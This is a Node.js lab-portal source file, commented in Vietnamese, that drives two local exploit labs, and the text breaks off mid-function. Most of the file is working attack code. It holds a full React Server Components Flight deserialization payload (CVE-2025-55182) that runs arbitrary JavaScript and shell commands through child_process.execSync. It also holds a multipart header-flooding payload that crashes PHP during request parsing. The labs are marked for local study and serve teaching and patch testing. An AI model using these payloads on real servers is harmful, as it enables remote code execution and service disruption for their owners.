'use strict';
/**
 * portal/server.js — DVWA-style portal cho 2 CVE.
 *
 *   GET  /                              -> UI
 *   GET  /api/labs                      -> danh sach lab + trang thai
 *   GET  /api/labs/:id                  -> chi tiet
 *   POST /api/labs/:id/mode {mode}      -> vulnerable | patched
 *   POST /api/labs/:id/fire             -> chay PoC, tra verdict
 *
 * Portal chi goi HTTP toi 3 backend trong cung compose network:
 *   react2shell         : node + react-server-dom-webpack (doi ban bang npm)
 *   php2shell           : php:8.4.26-apache (dinh)
 *   php2shell-patched   : php:8.4.27-apache (da va)
 *
 * LOCAL STUDY ONLY.
 */
const http = require('http');
const fs = require('fs');
const path = require('path');
const { URL } = require('url');

const PORT = parseInt(process.env.PORT || '8080', 10);
const REACT_URL = process.env.REACT_LAB_URL || 'http://react2shell:4001';
const PHP_VULN_URL = process.env.PHP_LAB_URL || 'http://php2shell:80';
const PHP_PATCHED_URL = process.env.PHP_PATCHED_URL || 'http://php2shell-patched:80';

const state = {
  react2shell: { mode: 'vulnerable', cached: null },
  php2shell: { mode: 'vulnerable', cached: null },
};

/* ------------------------------ helpers -------------------------------- */

function fetchText(url, { method = 'GET', body = null, headers = {}, timeout = 20000 } = {}) {
  return new Promise((resolve, reject) => {
    const u = new URL(url);
    const req = http.request(
      { hostname: u.hostname, port: u.port || 80, path: u.pathname + u.search, method, headers, timeout },
      (res) => {
        let data = '';
        res.on('data', (c) => (data += c));
        res.on('end', () => resolve({ status: res.statusCode, body: data }));
      }
    );
    req.on('timeout', () => { req.destroy(new Error(`timeout ${url}`)); });
    req.on('error', reject);
    if (body) req.write(body); // Buffer hoac string deu duoc ghi nguyen
    req.end();
  });
}

async function fetchJson(url, opts) {
  const r = await fetchText(url, opts);
  try { return { ...JSON.parse(r.body), _status: r.status }; }
  catch { return { _status: r.status, _raw: r.body.slice(0, 400) }; }
}

function readJsonBody(req) {
  return new Promise((resolve) => {
    let s = '';
    req.on('data', (c) => (s += c));
    req.on('end', () => { try { resolve(s ? JSON.parse(s) : {}); } catch { resolve({}); } });
  });
}

function sendJson(res, code, obj) {
  res.writeHead(code, { 'content-type': 'application/json; charset=utf-8', 'cache-control': 'no-store' });
  res.end(JSON.stringify(obj, null, 2));
}

/* --------------------------- PHP PoC (RCE precondition) ----------------- */

function phpTarget(mode) {
  return mode === 'patched' ? PHP_PATCHED_URL : PHP_VULN_URL;
}

function nestedName(base, depth) {
  let s = base;
  for (let i = 0; i < depth; i++) s += `[k${i}]`;
  return s;
}

function phpProbe(target, idx, o) {
  return new Promise((resolve) => {
    const u = new URL(target);
    const boundary = `----portal109618${idx}`;
    const t0 = Date.now();
    const req = http.request(
      {
        hostname: u.hostname,
        port: u.port || 80,
        path: '/',
        method: 'POST',
        headers: {
          'content-type': `multipart/form-data; boundary=${boundary}`,
          connection: 'close',
          'user-agent': 'cve-multi-lab/1.0',
        },
        timeout: 25000,
      },
      (res) => {
        let body = '';
        res.on('data', (c) => { if (body.length < 400) body += c; });
        res.on('end', () => resolve({ http: res.statusCode, ms: Date.now() - t0, body: body.trim() }));
      }
    );
    req.on('timeout', () => { req.destroy(); resolve({ http: 'TIMEOUT', ms: Date.now() - t0, body: '' }); });
    req.on('error', (e) => resolve({ http: 'ERR', ms: Date.now() - t0, body: e.code || e.message }));

    for (let p = 0; p < o.parts; p++) {
      req.write(`--${boundary}\r\nContent-Disposition: form-data; name="${nestedName('f' + p, o.nest)}"\r\n\r\nv\r\n`);
      req.write(`--${boundary}\r\nContent-Disposition: form-data; name="h${p}"\r\n`);
      let buf = '';
      for (let h = 0; h < o.headers; h++) {
        buf += `X-Pad-${h}: ${'a'.repeat(32)}\r\n`;
        if (buf.length > 65536) { req.write(buf); buf = ''; }
      }
      if (buf) req.write(buf);
      req.write('\r\nv\r\n');
      for (let e = 0; e < o.empties; e++) {
        req.write(
          `--${boundary}\r\nContent-Disposition: form-data; name="${nestedName('u' + p + '_' + e, o.nest)}"; ` +
          `filename=""\r\nContent-Type: application/octet-stream\r\n\r\n\r\n`
        );
      }
    }
    req.write(`--${boundary}--\r\n`);
    req.end();
  });
}

const PHP_POC = { headers: 200000, parts: 2, empties: 200, nest: 4, rounds: 2 };

/* ------------------------------- labs ---------------------------------- */

async function reactInfo() {
  const st = await fetchJson(`${REACT_URL}/status`, { timeout: 8000 });
  const version = st.react_server_dom_webpack || null;
  const known = typeof st.known_vulnerable === 'boolean' ? st.known_vulnerable : null;
  if (version) {
    state.react2shell.cached = { version, known };
    state.react2shell.mode = known ? 'vulnerable' : 'patched';
  }
  return {
    id: 'react2shell',
    name: 'React2Shell',
    cve: 'CVE-2025-55182',
    severity: '10.0 CRITICAL',
    kind: 'Deserialization (Flight) → RCE',
    mode: state.react2shell.mode,
    version: version || state.react2shell.cached?.version || '?',
    known_vulnerable: known,
    reachable: st._status === 200,
    note: 'Node + react-server-dom-webpack (không qua Next.js)',
  };
}

async function phpInfo() {
  const target = phpTarget(state.php2shell.mode);
  let r;
  try { r = await fetchText(target + '/', { timeout: 8000 }); }
  catch (e) { return { id: 'php2shell', reachable: false, error: e.message, mode: state.php2shell.mode }; }
  const m = /php=([0-9.]+)/.exec(r.body || '');
  const version = m ? m[1] : null;
  return {
    id: 'php2shell',
    name: 'PHP2Shell',
    cve: 'CVE-2026-109618',
    severity: '9.8 CRITICAL',
    kind: 'OOM + longjmp → invalid request state → RCE',
    mode: state.php2shell.mode,
    version: version || state.php2shell.cached?.version || '?',
    known_vulnerable: state.php2shell.mode === 'vulnerable',
    reachable: r.status === 200,
    note: 'Apache mod_php (đường đã được chứng minh)',
  };
}

// "App form" per-lab: submit nhu user thong thuong.
//   Low (easy): request van tao (khong payload), lab tra ve ket qua binh thuong
//   High (hard): kem payload dung CVE de kich hoat
async function submitReactForm(text, diff) {
  const boundary = '----portalform55182' + Date.now();
  let POC;

  if (diff === 'hard') {
    // Payload Flight dung CVE (ben trong "message")
    POC = {
      '0': '$1',
      '1': {
        status: 'resolved_model',
        reason: 0,
        _response: '$4',
        value: '{"then":"$3:map","0":{"then":"$B3"},"length":1}',
        then: '$2:then',
      },
      '2': '$@3',
      '3': [],
      '4': {
        _prefix: `console.log("FORM_PWNED_7x7+1=" + (7*7+1) + " msg=" + ${JSON.stringify(text || '')});//`,
        _formData: { get: '$3:constructor:constructor' },
        _chunks: '$2:_response:_chunks',
      },
    };
  } else {
    // Low: mot field binh thuong
    POC = { 'msg': text || '' };
  }

  let body = '';
  for (const k of Object.keys(POC)) {
    body += `--${boundary}\r\nContent-Disposition: form-data; name="${k}"\r\n\r\n${JSON.stringify(POC[k])}\r\n`;
  }
  body += `--${boundary}--\r\n`;

  const headers = { 'content-type': `multipart/form-data; boundary=${boundary}`, 'user-agent': 'cve-multi-lab-portal/1.0' };
  const rawRequest =
    `POST /action HTTP/1.1\r\nHost: react2shell\r\n` +
    `Content-Type: ${headers['content-type']}\r\n` +
    `Content-Length: ${Buffer.byteLength(body)}\r\n\r\n` + body;

  const t0 = Date.now();
  const reqPromise = fetchText(`${REACT_URL}/action`, { method: 'POST', headers, body, timeout: 9000 })
    .catch((e) => ({ status: 'ERR', body: String(e.message) }));
  const resp = await Promise.race([
    reqPromise,
    new Promise((r) => setTimeout(() => r({ status: 'TIMEOUT_LOCAL', body: '' }), 4000)),
  ]);
  const elapsed = Date.now() - t0;

  let stats = null;
  const deadline = Date.now() + 4000;
  do {
    try {
      stats = await fetchJson(`${REACT_URL}/stats`, { timeout: 2500 });
      const ls = (stats && stats.console_log) || [];
      if (ls.some((l) => String(l).includes('FORM_PWNED_7x7+1=50'))) break;
    } catch { /* ignore */ }
    if (Date.now() < deadline) await new Promise((r) => setTimeout(r, 250));
  } while (Date.now() < deadline);

  const logs = ((stats && stats.console_log) || []).map(String);
  const pwned = logs.some((l) => String(l).includes('FORM_PWNED_7x7+1=50'));
  const timedOut = resp.status === 'ERR' || resp.status === 'TIMEOUT' || resp.status === 'TIMEOUT_LOCAL';
  const isHard = diff === 'hard';

  const verdict = pwned ? 'VULNERABLE' : (isHard ? (timedOut ? 'NOT_TRIGGERED' : 'PATCHED') : 'NOT_TRIGGERED');

  return {
    verdict,
    headline: pwned
      ? 'Form submit → RCE (lỗi được kích hoạt qua form)'
      : isHard
        ? (timedOut ? 'Payload treo — kiểm tra console server' : 'Bản vá chặn payload')
        : 'Form submit an toàn (Low)',
    summary: pwned
      ? `Message "${text}" chứa payload Flight → server decodeReply → gadget chạy. Console server: ${logs.filter((l) => l.includes('FORM_PWNED')).slice(-1)[0] || ''}`
      : isHard
        ? 'Payload Flight đã gửi nhưng không chạy (bản vá, hoặc lỗi path).'
        : `Message "${text}" được xử lý bình thường (không có lỗi).`,
    raw_request: rawRequest,
    evidence: {
      'Form action': `POST ${REACT_URL}/action`,
      'Difficulty': isHard ? 'High' : 'Low',
      'Message bạn nhập': String(text || '').slice(0, 100),
      'HTTP client thấy': timedOut ? `không có response sau ${elapsed}ms` : `HTTP ${resp.status} sau ${elapsed}ms`,
      'Console server': logs.length ? JSON.stringify(logs.slice(-2)) : '[]',
      'rsdw_version': stats ? stats.rsdw_version : null,
    },
  };
}

// PHP form: submit comment nhu app, High kem payload OOM.
async function submitPhpForm(text, diff) {
  const boundary = '----portalform109618' + Date.now();
  const o = diff === 'hard' ? { headers: 60000, empties: 120, nest: 3 } : { headers: 5, empties: 0, nest: 0 };
  const safe = String(text || '').slice(0, 120);

  let body = '';
  const push = (s) => { body += s; };
  if (o.empties > 0 || o.headers > 5) {
    // Hard: comment duoc goi trong part co rat nhieu header
    push(`--${boundary}\r\n`);
    push(`Content-Disposition: form-data; name="comment"\r\n`);
    let buf = '';
    for (let h = 0; h < o.headers; h++) {
      buf += `X-Pad-${h}: ${'a'.repeat(32)}\r\n`;
      if (buf.length > 65536) { push(buf); buf = ''; }
    }
    if (buf) push(buf);
    push('\r\n');
    push(`${safe}\r\n`);
    for (let e = 0; e < o.empties; e++) {
      const name = `a${e}[k0][k1][k2]`;
      push(`--${boundary}\r\nContent-Disposition: form-data; name="${name}"; filename=""\r\nContent-Type: application/octet-stream\r\n\r\n\r\n`);
    }
  } else {
    push(`--${boundary}\r\nContent-Disposition: form-data; name="comment"\r\n\r\n${safe}\r\n`);
  }
  push(`--${boundary}--\r\n`);

  const bytes = Buffer.byteLength(body);
  const head = body.slice(0, 700);
  const tail = body.slice(-150);
  const omitted = Math.max(0, bytes - head.length - tail.length);
  const rawRequest =
    `POST / HTTP/1.1\r\nHost: php2shell\r\n` +
    `Content-Type: multipart/form-data; boundary=${boundary}\r\n` +
    `Content-Length: ${bytes}\r\n\r\n` +
    head + (omitted > 0 ? `\r\n... [cat ${omitted} bytes] ...\r\n` : '') + tail;

  const t0 = Date.now();
  let resp;
  try {
    resp = await fetchText(`${PHP_VULN_URL}/`, {
      method: 'POST',
      headers: { 'content-type': `multipart/form-data; boundary=${boundary}`, 'user-agent': 'cve-multi-lab-portal/1.0' },
      body,
      timeout: 45000,
    });
  } catch (e) {
    resp = { status: 'ERR', body: String(e.message) };
  }
  const ms = Date.now() - t0;
  const isHard = diff === 'hard';
  const s = resp.status;

  const verdict = isHard && s === 500 ? 'VULNERABLE' : (s === 200 ? 'NOT_TRIGGERED' : 'NOT_TRIGGERED');

  return {
    verdict,
    headline: isHard && s === 500
      ? 'Form submit → OOM trước app (lỗi được kích hoạt qua form)'
      : isHard ? 'Payload gửi rồi nhưng vẫn 200' : 'Form submit an toàn (Low)',
    summary: isHard && s === 500
      ? `Comment "${safe}" gửi kèm header/empty-file → PHP OOM trong lúc parse; index.php chưa chạy. Đây là tiền đề RCE (CVE-2026-109618).`
      : isHard ? `Payload ${bytes} bytes nhưng server vẫn trả ${s}. Có thể bản vá đã áp, hoặc payload chưa đủ mạnh.`
        : `Comment "${safe}" được xử lý bình thường.`,
    raw_request: rawRequest,
    evidence: {
      'Form action': `POST ${PHP_VULN_URL}/`,
      'Difficulty': isHard ? 'High' : 'Low',
      'Comment bạn nhập': safe,
      'HTTP client thấy': s === 'ERR' ? `lỗi: ${resp.body}` : `HTTP ${s} sau ${ms}ms`,
      'Payload size': `${bytes} bytes (${o.headers} header, ${o.empties} empty file/part)`,
      'Ý nghĩa': s === 500
        ? '500 + log "Allowed memory size ... Unknown on line 0" = app chưa chạy'
        : '200 + app-ok = comment được xử lý',
    },
  };
}

// Gui payload JS nguyen van do nguoi dung nhap (lam _prefix), tra console server.
async function sendCustomPrefix(prefix, tag) {
  const boundary = '----portaljs' + Date.now();
  const POC = {
    '0': '$1',
    '1': {
      status: 'resolved_model',
      reason: 0,
      _response: '$4',
      value: '{"then":"$3:map","0":{"then":"$B3"},"length":1}',
      then: '$2:then',
    },
    '2': '$@3',
    '3': [],
    '4': {
      _prefix: prefix,
      _formData: { get: '$3:constructor:constructor' },
      _chunks: '$2:_response:_chunks',
    },
  };

  let body = '';
  for (const k of Object.keys(POC)) {
    body += `--${boundary}\r\nContent-Disposition: form-data; name="${k}"\r\n\r\n${JSON.stringify(POC[k])}\r\n`;
  }
  body += `--${boundary}--\r\n`;

  const headers = { 'content-type': `multipart/form-data; boundary=${boundary}`, 'user-agent': 'cve-multi-lab-portal/1.0' };
  const rawRequest =
    `POST /action HTTP/1.1\r\nHost: react2shell\r\n` +
    `Content-Type: ${headers['content-type']}\r\n` +
    `Content-Length: ${Buffer.byteLength(body)}\r\n\r\n` + body;

  const t0 = Date.now();
  const reqPromise = fetchText(`${REACT_URL}/action`, { method: 'POST', headers, body, timeout: 15000 })
    .catch((e) => ({ status: 'ERR', body: String(e.message) }));
  const resp = await Promise.race([
    reqPromise,
    new Promise((r) => setTimeout(() => r({ status: 'TIMEOUT_LOCAL', body: '' }), 5000)),
  ]);
  const elapsed = Date.now() - t0;

  let stats = null;
  const deadline = Date.now() + 5000;
  do {
    try {
      stats = await fetchJson(`${REACT_URL}/stats`, { timeout: 2500 });
      const ls = (stats && stats.console_log) || [];
      if (ls.length) break;
    } catch { /* ignore */ }
    if (Date.now() < deadline) await new Promise((r) => setTimeout(r, 250));
  } while (Date.now() < deadline);

  const logs = ((stats && stats.console_log) || []).map(String);
  const vulnerable = stats ? stats.known_vulnerable === true : null;
  const printed = logs.filter((l) => !/^\[deploy\]/.test(l));

  const verdict = printed.length ? 'VULNERABLE'
    : (vulnerable === false ? 'PATCHED' : (stats ? 'NOT_TRIGGERED' : 'ERROR'));

  return {
    verdict,
    headline: printed.length
      ? 'Payload JS của bạn đã chạy trong process Node'
      : verdict === 'PATCHED' ? 'Bản vá chặn payload' : 'Không thấy log từ payload',
    summary: printed.length
      ? `Server in ra: ${printed.slice(-2).join(' | ').slice(0, 200)}. Payload được biên dịch bằng Function() và thực thi khi await decodeReply().`
      : verdict === 'PATCHED'
        ? '19.1.2 chặn prototype walk → Function không được gọi → console không in gì.'
        : 'Payload có thể không in gì (thêm console.log để xem) hoặc chưa tới parser.',
    raw_request: rawRequest,
    evidence: {
      '1. portal gui': `POST ${REACT_URL}/action (${Buffer.byteLength(body)} bytes, _prefix của bạn)`,
      '2. http client thay': resp.status === 'TIMEOUT_LOCAL'
        ? `không có response sau ${elapsed}ms (gadget chiếm thenable)`
        : `HTTP ${resp.status} sau ${elapsed}ms`,
      '3. payload của bạn': prefix.slice(0, 300),
      '4. console server': logs.length ? JSON.stringify(logs.slice(-5)) : '[]',
      '5. rsdw': stats ? `${stats.rsdw_version} (known_vulnerable=${stats.known_vulnerable})` : '(không đọc được /stats)',
    },
  };
}

async function reactRceExec(cmd) {
  const boundary = '----portalexec' + Date.now();
  const safe = String(cmd || '').slice(0, 200);

  // _prefix: lay child_process qua process.mainModule (khong co require trong scope gadget)
  const prefix =
    '(function(){var cp=process.mainModule.require("child_process");' +
    'var o=cp.execSync(' + JSON.stringify(safe) + ',{encoding:"utf8",timeout:8000});' +
    'console.log("__PWN_BEGIN__\\n"+o+"__PWN_END__");})();//';

  const POC = {
    '0': '$1',
    '1': {
      status: 'resolved_model',
      reason: 0,
      _response: '$4',
      value: '{"then":"$3:map","0":{"then":"$B3"},"length":1}',
      then: '$2:then',
    },
    '2': '$@3',
    '3': [],
    '4': {
      _prefix: prefix,
      _formData: { get: '$3:constructor:constructor' },
      _chunks: '$2:_response:_chunks',
    },
  };

  let body = '';
  const parts = [];
  for (const k of Object.keys(POC)) {
    const v = JSON.stringify(POC[k]);
    body += `--${boundary}\r\nContent-Disposition: form-data; name="${k}"\r\n\r\n${v}\r\n`;
    parts.push({ name: k, value: v });
  }
  body += `--${boundary}--\r\n`;

  const headers = {
    'content-type': `multipart/form-data; boundary=${boundary}`,
    'user-agent': 'cve-multi-lab-portal/1.0',
  };
  const rawRequest =
    `POST /action HTTP/1.1\r\nHost: react2shell\r\n` +
    `Content-Type: ${headers['content-type']}\r\n` +
    `Content-Length: ${Buffer.byteLength(body)}\r\n` +
    `User-Agent: ${headers['user-agent']}\r\n\r\n` + body;

  const t0 = Date.now();
  const reqPromise = fetchText(`${REACT_URL}/action`, { method: 'POST', headers, body, timeout: 15000 })
    .catch((e) => ({ status: 'ERR', body: String(e.message) }));
  const resp = await Promise.race([
    reqPromise,
    new Promise((r) => setTimeout(() => r({ status: 'TIMEOUT_LOCAL', body: '' }), 6000)),
  ]);
  const elapsed = Date.now() - t0;

  // Doi console server bat output (gadget lam promise khong resolve -> phai poll).
  let stats = null;
  const deadline = Date.now() + 6000;
  do {
    try {
      stats = await fetchJson(`${REACT_URL}/stats`, { timeout: 2500 });
      const ls = (stats && stats.console_log) || [];
      if (ls.some((l) => String(l).includes('__PWN_BEGIN__'))) break;
    } catch { /* ignore */ }
    if (Date.now() < deadline) await new Promise((r) => setTimeout(r, 250));
  } while (Date.now() < deadline);

  const logs = ((stats && stats.console_log) || []).map(String);
  const joined = logs.join('\n');
  const m = /__PWN_BEGIN__\n?([\s\S]*?)\n?__PWN_END__/.exec(joined);
  const output = m ? m[1].trim() : null;

  const vulnerable = stats ? stats.known_vulnerable === true : null;
  const verdict = output ? 'VULNERABLE' : (vulnerable === false ? 'PATCHED' : 'NOT_TRIGGERED');

  return {
    verdict,
    headline: output
      ? 'RCE — lệnh đã chạy trong container'
      : verdict === 'PATCHED' ? 'Bản vá chặn payload' : 'Không nhận được output lệnh',
    summary: output
      ? `Gadget gọi child_process.execSync(${JSON.stringify(safe)}) ngay trong process Node của lab; output lấy từ console server. Chỉ trong container lab.`
      : verdict === 'PATCHED'
        ? '19.1.2 chặn prototype walk nên không tới được Function, lệnh không chạy.'
        : 'Payload treo hoặc lỗi; xem console server.',
    raw_request: rawRequest,
    command: safe,
    command_output: output,
    evidence: {
      '1. portal gui': `POST ${REACT_URL}/action (${Buffer.byteLength(body)} bytes, ${parts.length} field)`,
      '2. http client thay': resp.status === 'TIMEOUT_LOCAL'
        ? `khong co response sau ${elapsed}ms (gadget chiem thenable)`
        : `HTTP ${resp.status} sau ${elapsed}ms`,
      '3. lenh da chay': safe,
      '4. output (tu console server)': output === null ? '(khong co)' : output,
      '5. rsdw': stats ? `${stats.rsdw_version} (known_vulnerable=${stats.known_vulnerable})` : '(khong doc duoc /stats)',
    },
    request_fields: parts,
  };
}

async function fireReact(opts) {
  const mode = (opts && opts.mode) || 'marker';

  // RCE that: chay lenh trong container
  if (mode === 'exec') {
    return reactRceExec((opts && opts.cmd) || 'id; hostname; uname -a');
  }

  // Nguoi dung tu tay gui payload JS nguyen van (duoc dung lam _prefix)
  if (mode === 'js') {
    const raw = String(opts.js || '').trim();
    if (!raw) return { verdict: 'ERROR', headline: 'Thiếu payload JS', summary: 'Nhập JS trước.', evidence: {} };
    const prefix = /\/\/\s*$/.test(raw) ? raw : raw + '//';
    return sendCustomPrefix(prefix, 'MY_JS');
  }

  // Mode marker: payload goc (console.log 7*7+1), giu nguyen de doi chieu
  const boundary = '----portal55182' + Date.now();
  const POC = {
    '0': '$1',
    '1': {
      status: 'resolved_model',
      reason: 0,
      _response: '$4',
      value: '{"then":"$3:map","0":{"then":"$B3"},"length":1}',
      then: '$2:then',
    },
    '2': '$@3',
    '3': [],
    '4': {
      _prefix: 'console.log("RCE_MARKER_7x7+1=" + (7*7+1));//',
      _formData: { get: '$3:constructor:constructor' },
      _chunks: '$2:_response:_chunks',
    },
  };

  let body = '';
  const parts = [];
  for (const k of Object.keys(POC)) {
    const v = JSON.stringify(POC[k]);
    body += `--${boundary}\r\nContent-Disposition: form-data; name="${k}"\r\n\r\n${v}\r\n`;
    parts.push({ name: k, value: v });
  }
  body += `--${boundary}--\r\n`;

  const headers = {
    'content-type': `multipart/form-data; boundary=${boundary}`,
    'user-agent': 'cve-multi-lab-portal/1.0',
  };
  const rawRequest =
    `POST /action HTTP/1.1\r\nHost: react2shell\r\n` +
    `Content-Type: ${headers['content-type']}\r\n` +
    `Content-Length: ${Buffer.byteLength(body)}\r\n` +
    `User-Agent: ${headers['user-agent']}\r\n\r\n` +
    body;

  const t0 = Date.now();
  const reqPromise = fetchText(`${REACT_URL}/action`, { method: 'POST', headers, body, timeout: 9000 })
    .catch((e) => ({ status: 'ERR', body: String(e.message) }));
  const resp = await Promise.race([
    reqPromise,
    new Promise((r) => setTimeout(() => r({ status: 'TIMEOUT_LOCAL', body: '' }), 4000)),
  ]);
  const elapsed = Date.now() - t0;

  let stats = null;
  const deadline = Date.now() + 4000;
  do {
    try {
      stats = await fetchJson(`${REACT_URL}/stats`, { timeout: 2500 });
      const ls = (stats && stats.console_log) || [];
      if (ls.some((l) => String(l).includes('RCE_MARKER_7x7+1=50'))) break;
    } catch { /* ignore */ }
    if (Date.now() < deadline) await new Promise((r) => setTimeout(r, 250));
  } while (Date.now() < deadline);

  const logs = (stats && stats.console_log) || [];
  const rce = logs.some((l) => String(l).includes('RCE_MARKER_7x7+1=50'));
  const timedOut = resp.status === 'ERR' || resp.status === 'TIMEOUT' || resp.status === 'TIMEOUT_LOCAL';
  const entry = stats && stats.requests && stats.requests[0];
  const verdict = rce ? 'VULNERABLE' : (timedOut ? 'NOT_TRIGGERED' : 'PATCHED');

  return {
    verdict,
    headline: rce ? 'RCE TRIGGERED (qua HTTP)' : (timedOut ? 'Request treo' : 'Không trigger'),
    summary: rce
      ? 'Portal gui POST /action that qua HTTP; server goi await decodeReply nen thenable cua attacker duoc JS goi -> console.log chay va in marker.'
      : timedOut
        ? 'Request treo: gadget co the da chiem thenable. Kiem tra console_log.'
        : 'Payload chi decode thanh data (ban va 19.1.2).',
    raw_request: rawRequest,
    evidence: {
      '1. portal gui': `POST ${REACT_URL}/action (${Buffer.byteLength(body)} bytes, ${parts.length} field)`,
      '2. http client thay': timedOut ? `khong co response sau ${elapsed}ms (gadget chiem thenable)` : `HTTP ${resp.status} sau ${elapsed}ms`,
      '3. server ghi nhan': entry
        ? `path=${entry.path}, bytes=${entry.bytes}, fields=${entry.fields.map((f) => f.name).join(',')}`
        : '(chua co trong /stats)',
      '4. console server': logs.length ? JSON.stringify(logs.slice(-3)) : '[]',
      '5. body server tra ve': resp.body
        ? String(resp.body).slice(0, 200)
        : (resp.status === 'TIMEOUT_LOCAL' ? '(khong co response)' : '(rong)'),
      'rsdw_version': stats ? stats.rsdw_version : null,
      'known_vulnerable': stats ? stats.known_vulnerable : null,
    },
    request_fields: parts,
  };
}
async function firePhp(opts) {
  const target = phpTarget(state.php2shell.mode);
  const other = state.php2shell.mode === 'vulnerable' ? PHP_PATCHED_URL : PHP_VULN_URL;
  const boundary = '----portal109618' + Date.now();
  const o = PHP_POC;

  // Dung payload THAT: nhieu header + empty file control + ten field long nhau.
  const chunks = [];
  let bytes = 0;
  const push = (s) => { chunks.push(s); bytes += Buffer.byteLength(s); };

  for (let p = 0; p < o.parts; p++) {
    push(`--${boundary}\r\nContent-Disposition: form-data; name="f${p}[k0][k1][k2][k3]"\r\n\r\nv\r\n`);
    push(`--${boundary}\r\nContent-Disposition: form-data; name="h${p}"\r\n`);
    let buf = '';
    for (let h = 0; h < o.headers; h++) {
      buf += `X-Pad-${h}: ${'a'.repeat(32)}\r\n`;
      if (buf.length > 65536) { push(buf); buf = ''; }
    }
    if (buf) push(buf);
    push('\r\nv\r\n');
    for (let e = 0; e < o.empties; e++) {
      push(`--${boundary}\r\nContent-Disposition: form-data; name="u${p}_${e}[k]"; filename=""\r\nContent-Type: application/octet-stream\r\n\r\n\r\n`);
    }
  }
  push(`--${boundary}--\r\n`);

  const body = chunks.join('');
  const head = body.slice(0, 900);
  const tail = body.slice(-200);
  const omitted = Math.max(0, bytes - head.length - tail.length);
  const rawRequest =
    `POST / HTTP/1.1\r\nHost: ${new URL(target).host}\r\n` +
    `Content-Type: multipart/form-data; boundary=${boundary}\r\n` +
    `Content-Length: ${bytes}\r\nUser-Agent: cve-multi-lab-portal/1.0\r\n\r\n` +
    head + (omitted > 0 ? `\r\n... [cat bot ${omitted} bytes] ...\r\n` : '') + tail;

  const t0 = Date.now();
  let resp;
  try {
    resp = await fetchText(target + '/', {
      method: 'POST',
      headers: { 'content-type': `multipart/form-data; boundary=${boundary}`, 'user-agent': 'cve-multi-lab-portal/1.0', 'content-length': String(Buffer.byteLength(body)) },
      body: Buffer.from(body, 'utf8'),
      timeout: 45000,
    });
  } catch (e) {
    resp = { status: 'ERR', body: String(e.message) };
  }
  const ms = Date.now() - t0;

  let cross = null;
  try {
    const c = await phpProbe(other, 99, { ...PHP_POC, parts: 1, headers: 120000, empties: 60 });
    cross = { target: other, http: c.http };
  } catch { /* ignore */ }

  const s = resp.status;
  const bodyTxt = String(resp.body || '');
  const oom503 = s === 503 && /Service Unavailable|temporarily unable/i.test(bodyTxt);
  let verdict = 'NOT_TRIGGERED';
  if (s === 500 || (s === 'ERR' && /socket|broken|ECONN/i.test(bodyTxt))) verdict = 'VULNERABLE';
  else if (oom503) verdict = 'VULNERABLE'; // Apache ngat vi FPM abort (OOM) -> day cung la trigger
  else if (s === 200) verdict = 'PATCHED';

  return {
    verdict,
    headline:
      verdict === 'VULNERABLE' ? 'OOM truoc application code'
        : verdict === 'PATCHED' ? 'Request xu ly binh thuong' : 'Khong ket luan',
    summary:
      verdict === 'VULNERABLE'
        ? (oom503
          ? 'PHP-FPM OOM thi abort giua stream (Apache: Broken pipe sending stdin) -> tra 503. OOM dien ra trong php_request_startup, TRUOC khi index.php chay. Day la TIEN DE cua RCE, khong phai shell.'
          : 'Portal gui multipart that qua HTTP; PHP OOM trong luc parse body (php_request_startup), truoc khi index.php chay. Tren mod_php shutdown van chay tren state nua voi. Day la TIEN DE cua RCE, khong phai shell.')
        : verdict === 'PATCHED'
          ? 'Ban va xu ly body vuot post_max_size mot cach em; app chay binh thuong, khong OOM.'
          : 'Can tang cuong do payload hoac giam memory_limit.',
    raw_request: rawRequest,
    evidence: {
      '1. portal gui': `POST ${target}/ (${bytes} bytes, ${o.parts} part, ${o.headers} header/part, ${o.empties} empty file/part)`,
      '2. http client thay': s === 'ERR' ? `loi: ${resp.body}` : `HTTP ${s} sau ${ms}ms`,
      '3. y nghia': s === 500
        ? 'PHP Fatal error "Allowed memory size ... exhausted ... Unknown on line 0" => app chua chay'
        : oom503
          ? '503 vi FPM OOM-abort giua stream (Broken pipe sending stdin trong apache log) => app chua chay'
          : s === 200 ? 'index.php chay binh thuong, khong OOM' : 'khong xac dinh',
      '4. cross-check': cross ? `${cross.target} -> HTTP ${cross.http}` : null,
      '5. body server tra ve': resp.body
        ? String(resp.body).slice(0, 200)
        : (oom503 ? '(503 HTML page - Apache chua kip proxy)' : '(rong)'),
      'content_type': `multipart/form-data; boundary=${boundary}`,
      'content_length': String(bytes),
    },
    request_summary: {
      total_bytes: bytes,
      parts: o.parts,
      headers_per_part: o.headers,
      empty_file_controls_per_part: o.empties,
      nested_depth: o.nest,
    },
  };
}

const LABS = {
  react2shell: { info: reactInfo, fire: fireReact },
  php2shell: { info: phpInfo, fire: firePhp },
};

async function switchMode(id, mode) {
  if (id === 'react2shell') {
    const j = await fetchJson(`${REACT_URL}/swap?mode=${encodeURIComponent(mode)}`, { timeout: 180000 });
    if (j.ok === false || j._status >= 400) throw new Error(j.error || 'swap failed');
    state.react2shell.mode = mode;
    state.react2shell.cached = { version: j.rsdw_version, known: j.known_vulnerable };
    return { ok: true, mode, version: j.rsdw_version, known_vulnerable: j.known_vulnerable };
  }
  if (id === 'php2shell') {
    // Hai container cố định: đổi mode = đổi target.
    state.php2shell.mode = mode;
    const info = await phpInfo();
    return { ok: info.reachable === true, mode, version: info.version };
  }
  throw new Error('unknown lab');
}

/* ------------------------------- HTTP ---------------------------------- */

const INDEX = fs.readFileSync(path.join(__dirname, 'public', 'index.html'), 'utf8');

const server = http.createServer(async (req, res) => {
  const url = new URL(req.url, `http://${req.headers.host}`);
  const p = url.pathname;

  try {
    if (req.method === 'GET' && (p === '/' || p === '/index.html')) {
      res.writeHead(200, { 'content-type': 'text/html; charset=utf-8' });
      res.end(INDEX);
      return;
    }

    if (req.method === 'GET' && p === '/api/labs') {
      const [a, b] = await Promise.all([reactInfo(), phpInfo()]);
      sendJson(res, 200, { labs: [a, b] });
      return;
    }

    const m = /^\/api\/labs\/([a-z0-9-]+)(?:\/(mode|fire))?$/.exec(p);
    if (m) {
      const id = m[1];
      const action = m[2];
      if (!LABS[id]) { sendJson(res, 404, { error: 'unknown lab' }); return; }

      if (req.method === 'GET' && !action) {
        sendJson(res, 200, await LABS[id].info());
        return;
      }
      if (req.method === 'POST' && action === 'mode') {
        const body = await readJsonBody(req);
        const mode = body.mode;
        if (mode !== 'vulnerable' && mode !== 'patched') {
          sendJson(res, 400, { error: 'mode must be vulnerable|patched' });
          return;
        }
        const r = await switchMode(id, mode);
        sendJson(res, 200, r);
        return;
      }
      if (req.method === 'POST' && action === 'fire') {
        const body = await readJsonBody(req);
        const r = await LABS[id].fire({
